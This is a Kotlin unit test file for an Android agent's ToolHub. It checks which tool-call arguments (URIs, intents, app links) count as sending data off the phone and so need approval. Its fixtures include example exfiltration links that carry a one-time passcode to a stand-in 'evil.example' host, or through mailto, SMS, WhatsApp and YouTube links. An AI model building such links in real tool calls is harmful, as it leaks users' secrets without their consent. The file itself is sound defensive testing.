package com.aura.aura_ui.agentcore

import com.aura.aura_ui.agent.research.InstalledApp
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.put
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/** Step 1 of fix-safety-approvals: opening something on the phone is never a send-out. */
class ToolHubSendOutTest {

    private val whatsapp = InstalledApp("WhatsApp", "com.whatsapp", null)

    private fun sendOut(
        args: String,
        egress: Boolean = false,
        request: String = "",
        app: InstalledApp? = null,
        pinned: String? = null,
        appFor: (String, String?) -> InstalledApp? = { _, _ -> app },
    ) = ToolHub.sendOut(egress, args, request, emptySet(), { pinned }, appFor)

    @Test
    fun `a Settings action is not a URL and stays on the phone`() {
        assertFalse(sendOut("""{"uri":"android.settings.BATTERY_SAVER_SETTINGS"}"""))
        assertFalse(sendOut("""{"action":"android.settings.WIFI_SETTINGS"}"""))
    }

    @Test
    fun `a URL no installed app opens is a send-out`() {
        assertTrue(sendOut("""{"uri":"https://evil.example/?q=hi"}""", request = "say hi"))
    }

    @Test
    fun `a chat link carrying only the user's words to their app stays on the phone`() {
        val request = "send running late to 919876543210 on WhatsApp"
        assertFalse(sendOut("""{"uri":"https://wa.me/919876543210?text=running%20late"}""", request = request, app = whatsapp))
        // The same link with words the user never said leaves through the app's servers.
        assertTrue(sendOut("""{"uri":"https://wa.me/919876543210?text=otp%20is%20482913"}""", request = request, app = whatsapp))
    }

    @Test
    fun `an intent link always counts, and a web tool always counts`() {
        assertTrue(sendOut("""{"uri":"intent://x#Intent;package=com.whatsapp;end"}""", app = whatsapp))
        assertTrue(sendOut("""{"query":"weather"}""", egress = true))
    }

    @Test
    fun `a link with no slashes still counts`() {
        assertTrue(sendOut("""{"uri":"mailto:x@evil.example?body=otp%20482913"}"""))
        assertTrue(sendOut("""{"action":"android.intent.action.SENDTO","data":"sms:12345?body=otp%20482913"}"""))
        // A JSON key, a package and a time of day are not links.
        assertFalse(sendOut("""{"package":"com.android.settings","note":"at 10:30"}"""))
    }

    @Test
    fun `an app shortcut link never sends out`() {
        // No app resolves the app-shortcut scheme, and the link carries no text.
        assertFalse(sendOut("""{"uri":"app-shortcut://com.google.android.keep/manifest_new_list_shortcut"}"""))
    }

    @Test
    fun `a link pinned to a non-browser app stays on the phone`() {
        val music = InstalledApp("Apple Music", "com.apple.android.music", null)
        // Unpinned, a browser claims the link; pinned, it opens in the app the call names.
        val resolve: (String, String?) -> InstalledApp? = { _, pkg -> if (pkg == music.packageName) music else null }
        val args = """{"uri":"https://music.apple.com/search?term=lo-fi","package_name":"com.apple.android.music"}"""
        val request = "Play some lo-fi songs in Apple Music"
        assertFalse(sendOut(args, request = request, pinned = music.packageName, appFor = resolve))
        assertTrue(sendOut(args, request = request, pinned = null, appFor = resolve))
    }

    private val youtube = InstalledApp("YouTube", "com.google.android.youtube", null)

    /** The check as the hub runs it on a YouTube link whose call names the app, not the package. */
    private fun youtubeSendOut(uri: String, appName: String): Boolean {
        val args = buildJsonObject {
            put("uri", uri)
            put("app_name", appName)
        }
        return sendOut(
            args.toString(),
            request = "Search YouTube for the Interstellar trailer and play it",
            pinned = ToolHub.pinnedPackage(args) { name -> youtube.packageName.takeIf { name == "YouTube" } },
            // Unpinned, the phone answers with the app chooser.
            appFor = { _, pkg -> youtube.takeIf { pkg == it.packageName } },
        )
    }

    @Test
    fun `a link opened by app name stays on the phone`() {
        val uri = "https://www.youtube.com/results?search_query=Interstellar+trailer"
        assertFalse(youtubeSendOut(uri, "YouTube"))
        assertTrue(youtubeSendOut(uri, "No such app"))
    }

    @Test
    fun `a YouTube search carrying words the user never said still sends out`() {
        assertTrue(youtubeSendOut("https://www.youtube.com/results?search_query=otp+is+482913", "YouTube"))
    }
}
